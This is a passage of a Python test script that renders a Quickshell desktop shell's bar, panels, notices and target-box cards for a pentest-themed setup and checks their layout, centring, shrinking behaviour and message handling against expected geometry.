            counts["places"] += 1
            if tall - lift - message["high"] - end < GUTTER or lift - 4 < GUTTER - 4:
                fail("whole", "%s %s" % (theme, name), "%s stands %.0f px under the card and %d over the screen's end" % (message["name"], tall - lift - message["high"] - end, lift))


def gives(where, chips, flags=("user", "root")):
    """The box on the bar in less and less room, each with what is in it: what goes, in its order, and never more than
    it must. The one with the most room holds all."""
    width = lambda it: it["x2"] - it["x"]
    first, last = None, 0
    for chip, inside in sorted(chips, key=lambda c: -c[0]["room"]):
        tags = {i["text"]: t for t in inside if t["t"] == "Tag" for i in inside if i["p"] > t["i"] and "text" in i and i["x2"] <= t["x2"] and i["x"] >= t["x"]}
        parts = {"difficulty": next((tags[t] for t in ("easy", "medium", "hard", "insane") if t in tags), None),
                 "time": next((it for it in inside if it.get("icon") == "timer"), None),
                 "name": next((it for it in inside if it.get("size") == 16 and "icon" not in it), None),
                 "address": next((it for it in inside if it.get("size") == 14 and "icon" not in it), None)}
        counts["rooms"] += 1
        if first is None:
            if chip.get("hidden"):
                return fail("whole", where, "the box is gone in %g px" % chip["room"])
            first = {name: width(it) for name, it in parts.items() if it}
            stamp = first.get("difficulty", 0) + 8
            # What stays to the last: the crosshair and the flags taken, with the air and the frame round them.
            least = 28 + width(next(it for it in inside if it.get("icon") == "crosshair")) + sum(8 + width(tags[t]) for t in flags if t in tags)
        if chip.get("hidden") or chip["room"] < least - 1:
            if bool(chip.get("hidden")) != (chip["room"] < least - 1):
                fail("whole", where, "the box is %s in %g px, and its flags need %g" % ("gone" if chip.get("hidden") else "there", chip["room"], least))
            continue
        name, address = parts["name"], parts["address"]
        if width(chip) > chip["room"] + 1:
            fail("whole", where, "%g px wide in %g" % (width(chip), chip["room"]))
        if not all(flag in tags for flag in flags):
            fail("whole", where, "a flag taken is not there in %g px" % chip["room"])
        # The parts go in this order: a part that is there has all after it.
        there = [bool(parts[p]) for p in first]
        if there != sorted(there):
            fail("whole", where, "in %g px: only %s" % (chip["room"], ", ".join(p for p in first if parts[p])))
        if there.count(False) < last:
            fail("whole", where, "more parts in %g px than in more room" % chip["room"])
        last = max(last, there.count(False))
        # The difficulty goes only when a short address would not make room for it, the time when a short name would not.
        if "difficulty" in first and not parts["difficulty"] and address and width(address) >= min(first["address"], 128) + stamp and ("name" not in first or name and width(name) >= first["name"]):
            fail("whole", where, "the difficulty is gone in %g px, with %g for the address" % (chip["room"], width(address)))
        for text in (name, address):
            if text and text["x2"] - text["end"] > 1.5:
                fail("whole", where, "%.0f px of nothing after %s in %g" % (text["x2"] - text["end"], text["text"], chip["room"]))
        # Cut at a letter, it can be so much shorter than its room.
        if parts["time"] and name and width(name) < min(first["name"], 96) - (15 if name["text"].endswith("…") else 1):
            fail("whole", where, "a name of %g px in %g, with the time beside it" % (width(name), chip["room"]))
    if last < 1:
        fail("whole", where, "nothing went in %g px" % chip["room"])


def ends(bar, under):
    """What stands on a bar from left to right; where the box is among it; how wide it and the two ends are, and the day
    with its gap; whether the day is there, the name of LHOST's interface, and the air round the tabs."""
    inside = list(under(bar["i"]))
    chips = [it for it in inside if it["t"] in ("Logo", "BarChip", "Stamp", "Lhost", "TargetChip")]
    held = {i["i"] for it in chips for i in under(it["i"])}
    things = sorted(chips + [it for it in inside if "text" in it and it["i"] not in held], key=lambda it: it["x"])
    at = next((n for n, it in enumerate(things) if it["t"] == "TargetChip"), None)
    split = next(n for n, it in enumerate(things) if it["t"] == "Lhost")
    dates, lhost = [it for it in things if "text" in it], [i["text"] for i in under(things[split]["i"]) if "text" in i and "icon" not in i]
    figures = [it for it in things[:split] if it["t"] == "BarChip" and len(next(i["text"] for i in under(it["i"]) if "text" in i)) == 1]
    return types.SimpleNamespace(
        things=things, at=at, box=things[at]["x2"] - things[at]["x"] if at is not None else 0,
        left=things[split - (2 if at is not None else 1)]["x2"] - bar["x"], right=bar["x2"] - things[split]["x"], day=dates[-1]["x"] - dates[0]["x"],
        dated=len(dates) > 1, named=len(lhost) > 1, offline=lhost == ["offline"], airy=not figures or figures[0]["x2"] - figures[0]["x"] > 30)


def strip(where, bar, there, full):
    """The bar on one screen: a gutter between its things, none past its ends, and the box in the middle of the screen or
    as near as the ends let it. An end gives way just when all of it would push the whole box aside: how wide they are,
    tells the widest bar. The day goes first, then the interface's name; on the left the air round the tabs."""
    things, at = there.things, there.at
    counts["bars"] += 1
    if things[0]["x"] < bar["x"] - 0.51 or things[-1]["x2"] > bar["x2"] + 0.51:
        fail("whole", where, "it goes from %g to %g on a bar of %g to %g" % (things[0]["x"], things[-1]["x2"], bar["x"], bar["x2"]))
    for a, b in zip(things, things[1:]):
        # The tabs stand closer, and so do the day and the clock.
        near = 4 if a["t"] == b["t"] == "BarChip" and a["p"] == b["p"] and b["x"] < (bar["x"] + bar["x2"]) / 2 else 12 if "text" in a and "text" in b else GUTTER
        if b["x"] - a["x2"] < near - 0.51:
            fail("whole", where, "%.1f px between %s and %s" % (b["x"] - a["x2"], a["t"], b["t"]))
    half = (bar["x2"] - bar["x"] - full.box) / 2 - GUTTER
    for what, seen_there, spare in (("the day", there.dated, half - full.right), ("the interface's name", there.named, half - full.right + full.day), ("the air round the tabs", there.airy, half - full.left)):
        if abs(spare) > 1.5 and seen_there != (spare > 0) and not (what == "the interface's name" and there.offline):
            fail("whole", where, "%s is %s, with %.0f px to spare" % (what, "there" if seen_there else "gone", spare))
    if at is not None:
        box, low, high = things[at], things[at - 1]["x2"] + GUTTER, things[at + 1]["x"] - GUTTER
        wide = box["x2"] - box["x"]
        want = min(max((bar["x"] + bar["x2"] - wide) / 2, low), max(low, high - wide))
        if abs(box["x"] - want) > 0.51:
            fail("lines", where, "the box begins at %g and not at %g, the middle or as near as its neighbours let it" % (box["x"], want))


def talk(steps, last):
    """Things are said while panels open and close and notices come in. A message has a card, or while a panel is open a
    place in that one's title bar, never both; a panel that opens or closes ends it. No notice is on the screen before
    the panel there is has closed: what comes meanwhile is told in its title bar."""
    before, came = {"panel": "", "saying": False, "covered": False, "notices": 0, "cards": 0}, 0
    for step in steps:
        said = step["said"]
        what, now, then = said["what"], said["now"], step["then"]
        where = "state %d, %s" % (step["n"], what + (" " + said["panel"] if what in ("open", "toggle") else ""))
        want = said["panel"] if what == "open" or what == "toggle" and before["panel"] != said["panel"] else "" if what in ("close", "toggle") else before["panel"]
        came += said["many"]
        muted = what == "theme" and before["panel"] == "looks"
        word = {"say": "VOLUME %s%%" % said["level"], "theme": "theme DARK", "notice": "notices 2" if said["many"] == 2 else "nmap " + ("Scan %d" if came % 3 else "Ports of scan %d") % came}.get(what)
        silent = muted or what == "notice" and not want
        for wrong, why in (
                (now["panel"] != want, "the panel is %s, not %s" % (now["panel"] or "none", want or "none")),
                (want != before["panel"] and now["saying"], "the panel changed and a message goes on"),
                (word and not silent and (not now["saying"] or now["word"] != word), "%s is not said" % word),
                (silent and now["saying"] and now["word"] == word, "%s is on the screen itself, and it is said as well" % word),
                (before["panel"] and not want and not now["covered"], "the panel is taken for gone while it fades"),
                (now["notices"] != min(4, before["notices"] + said["many"]), "%d notices have a card, not %d" % (now["notices"], min(4, before["notices"] + said["many"]))),
                (then["covered"] != bool(then["panel"]), "a panel is %s, and the screen counts as %s" % (then["panel"] or "closed", "covered" if then["covered"] else "free")),
                (now["covered"] and now["cards"] or not now["covered"] and now["cards"] != now["notices"], "%d notices of %d on the screen, which is %s" % (now["cards"], now["notices"], "covered" if now["covered"] else "free")),
                (not then["panel"] and then["cards"] != then["notices"], "%d notices of %d are back" % (then["cards"], then["notices"]))):
            if wrong:
                fail("whole", where, why)
        for state in (now, then):
            if state["card"] != (state["saying"] and not state["covered"]) or state["bar"] != (state["saying"] and state["panel"] != "") or state["card"] and state["panel"]:
                fail("whole", where, "a message with %s has %s and %s in a title bar" % (state["panel"] or "no panel", "a card" if state["card"] else "no card", "a place" if state["bar"] else "none"))
        counts["talks"] += 1
        before = then
    if not last["ended"]:
        fail("whole", "live", "a message does not end")
    if last["unseen"]:
        fail("whole", "live", "%d notices are let go that were never on the screen" % len(last["unseen"]))


def live(out):
    """The bar and the desk's card, as they come from one state to the next."""
    with open(os.path.join(out, "live.json"), encoding="utf-8") as f:
        *steps, last = json.load(f)
    talk(steps, last)
    boxes = collections.defaultdict(list)
    for step in steps:
        ip, name, level, user, rooted = step["box"]
        items, where = step["here"], "state %d, %s" % (step["n"], " ".join(w for w in (ip, name, level, "user" * user, "root" * rooted) if w) or "no box")
        counts["steps"] += 1
        if step["fresh"]:
            words = [collections.Counter(it["text"] for it in kept if "text" in it and "icon" not in it) for kept in (items, step["fresh"])]
            off = next(((a, b) for a, b in zip(items, step["fresh"]) if a != b), (items[-1], step["fresh"][-1]))
            fail("still", where, "not what a new one is: %s" % ("%s more, %s less" % tuple(", ".join(sorted((words[n] - words[1 - n]).elements())) or "nothing" for n in (0, 1)) if words[0] != words[1]
                 else "%s at %g to %g, not %g to %g" % (off[0].get("text") or off[0]["t"], off[0].get("x", 0), off[0].get("x2", 0), off[1].get("x", 0), off[1].get("x2", 0))))
        sharp(where, step["here"])
        under = within(items)
        bars = [(it, ends(it, under)) for it in items if it["t"] == "Strip"]
        for bar, there in bars:
            strip("%s, %d px" % (where, bar["x2"] + 32), bar, there, max(bars, key=lambda b: b[0]["x2"])[1])
        for it in items:
            if "room" in it and ip:
                boxes[tuple(step["box"])].append((it, list(under(it["i"]))))
    for (ip, name, level, user, rooted), chips in boxes.items():
        gives("live %s %s" % (ip, name), chips, ("user",) * user + ("root",) * rooted)
    if len(steps) < 160:
        fail("", "live", "%d states of 160" % len(steps))


def wired():
    """The windows need a session and are not drawn here: what ties them to what is said is read from their files."""
    for path, line in (("panels/PanelHost.qml", "item.said = Qt.binding(() => Ui.aside);"), ("osd/Osd.qml", "visible: !Ui.covered && (Ui.saying || card.opacity > 0)"),
                       ("osd/Owned.qml", 'if (Ui.panel !== "") root.shown = false;'), ("notices/Notices.qml", "visible: Notifs.cards.length > 0 && !Session.locked"), ("notices/Notices.qml", "values: Notifs.cards")):
        with open(os.path.join(REPO, "shell", path), encoding="utf-8") as f:
            if line not in f.read():
                fail("whole", path, "it does not have the line %s" % line)


def look(job):
    theme, out, inside = job
    draw(theme, out, inside)
    if theme == "live":
        live(out)
        return faults, counts
    scenes, lowest = {}, {}
    for name in sorted(os.listdir(out)):
        if not name.endswith(".json"):
            continue
        with open(os.path.join(out, name), encoding="utf-8") as f:
            scene = scenes[name[:-5]] = json.load(f)
        where = "%s %s" % (theme, name[:-5])
        counts["scenes"] += 1
        picture = Picture(os.path.join(out, name[:-5] + ".ppm"))
        middle(where, scene, picture)
        sharp(where, scene["items"])
        corners(where, scene, picture)
        caps(where, scene)
        if name.startswith("panel-"):
            panel(where, scene)
            if "keys" in name:
                sheet(where, scene)
        elif name.startswith("lock-"):
            lock(where, scene, picture)
        elif name.startswith("card-"):
            card(where, scene)
            lowest[name[:-5]] = picture.lowest() - 16
        elif name == "message-behind.json":
            if scene["items"]:
                fail("whole", where, "a card is drawn while a panel is open")
        elif name.startswith(("notice", "bar-", "message-")) and "room" not in name:
            if name.startswith("notice"):
                notice(where, scene)
            under = within(scene["items"])
            whole(where, seen(scene["items"], {it["i"]: it for it in scene["items"]}), set(), under)
    if len(scenes) < 60:
        fail("", theme, "%d scenes of 60" % len(scenes))
        return faults, counts
    apart(theme, scenes, lowest)
    for name, scene in scenes.items():
        if name.startswith("bar-room-"):
            under = within(scene["items"])
            gives("%s %s" % (theme, name), [(it, list(under(it["i"]))) for it in scene["items"] if "room" in it])
    # The card of an empty desk is no wider than a box's with its clock, whoever's name is on it.
    def wide(scene):
        faces = [it for it in scene["items"] if "box" in it]
        return max(it["x2"] for it in faces) - min(it["x"] for it in faces)
    for name in scenes:
        if name.startswith("card-none-"):
            box = scenes["card-box-" + name.split("-")[-1]]
            if wide(scenes[name]) > wide(box):
                fail("whole", "%s %s" % (theme, name), "%d px wide, and a box's card is %d" % (wide(scenes[name]), wide(box)))
    # A name's strip is as tall for one name as for the next.
    tall = collections.defaultdict(set)
    for scene in (scenes[name] for name in scenes if name.startswith("card-")):
        by, under = {it["i"]: it for it in scene["items"]}, within(scene["items"])
        for it in scene["items"]:
            if it["t"] == "Raised" and it["p"] in by and by[it["p"]]["t"] == "Plate":
                tall[next(i["size"] for i in under(it["i"]) if "text" in i)].add(round(it["y2"] - it["y"], 1))
    for size, high in tall.items():
        if len(high) > 1:
            fail("lines", theme, "names of %d px stand on strips %s px tall" % (size, " and ".join("%g" % v for v in sorted(high))))
    # What a scene shows, in the panel's own words. The launcher marks the letters that match.
    for name, word in (("target-error", "An address first: 10.10.11.42 or box.htb"), ("target-refused", "Not an address: clear the box"), ("target-back", "introductorynetworking"), ("target-again", "the old clock"), ("target-first", "The-Longest-Box-Name-That-Fits32"), ("launcher-again", "Back to the old clock")):
        if not any(re.sub("<[^>]*>", "", it.get("text", "")) == word for it in scenes["panel-" + name]["items"]):
            fail("still", "%s panel-%s" % (theme, name), "it does not say %s" % word)
    # Nor does anything in it move for an error.
    frames = lambda name: [(it["t"], it["x"], it["y"], it["x2"], it["y2"]) for it in scenes["panel-" + name]["items"] if "box" in it]
    for name in ("target-error", "target-refused", "target-slip"):
        counts["states"] += 1
        if frames(name) != frames("target-box"):
            fail("still", "%s panel-%s" % (theme, name), "the fields and buttons are not where they are without the error")
    # A panel is placed by the height it says it has settled on.
    for first, *others in (("target-box", "target-rooted", "target-error", "target-refused", "target-slip", "target-back", "target-again", "target-says-volume"), ("launcher", "launcher-typed", "launcher-nothing", "launcher-again")):
        for name in others:
            a, b = scenes["panel-" + first]["settled"], scenes["panel-" + name]["settled"]
            counts["states"] += 1
            if a != b:
                fail("still", theme, "%s settles on %g px and %s on %g: the panel moves" % (first, a, name, b))
    return faults, counts


def main():
    if not shutil.which("qs"):
        print("skipped: there is no Quickshell (qs) here to draw with")
        return 3
    wanted, keep = [a for a in sys.argv[1:] if a in PARTS] or list(PARTS), [a for a in sys.argv[1:] if a not in PARTS]
    # A terminal that closes is a Ctrl+C here: this folder goes, and all of it.
    if signal.getsignal(signal.SIGHUP) != signal.SIG_IGN:       # not with nohup
        signal.signal(signal.SIGHUP, signal.default_int_handler)
    with tempfile.TemporaryDirectory(prefix="riso-centred.") as top:
        jobs = ["dark", "light"] + ["live"] * bool({"lines", "sharp", "whole", "still"} & set(wanted))
        folders = [(theme, os.path.join(keep[0] if keep else top, theme), top) for theme in jobs]
        for _, folder, _ in folders:
            os.makedirs(folder, exist_ok=True)
        with Pool(3) as pool:
            for wrong, seen_there in pool.map(look, folders):
                faults.extend(wrong)
                counts.update(seen_there)
    wired()
    told = [line for part, line in faults if part in ("", *wanted)]
    for line in told[:40]:
        print("FAIL  " + line)
    if len(told) > 40:
        print("      and %d more" % (len(told) - 40))
    said = {"middle": "%d boxes with their contents in the middle" % counts["boxes"], "lines": "%d rows from line to line" % counts["rows"],
            "sharp": "%d frames on whole pixels, %d corners closed" % (counts["frames"], counts["corners"]), "whole": "nothing cut or covered, %d places of a message and %d in a panel's title bar, %d turns of what is said, %d bars, %d rooms for the box" % (counts["places"], counts["said"], counts["talks"], counts["bars"], counts["rooms"]), "still": "%d states in their panel's place, %d one after the other" % (counts["states"], counts["steps"])}
    print("%s  %d scenes: %s" % ("FAIL" if told else "ok  ", counts["scenes"], ", ".join(said[p] for p in wanted)))
    return 1 if told else 0


if __name__ == "__main__":
    sys.exit(main())
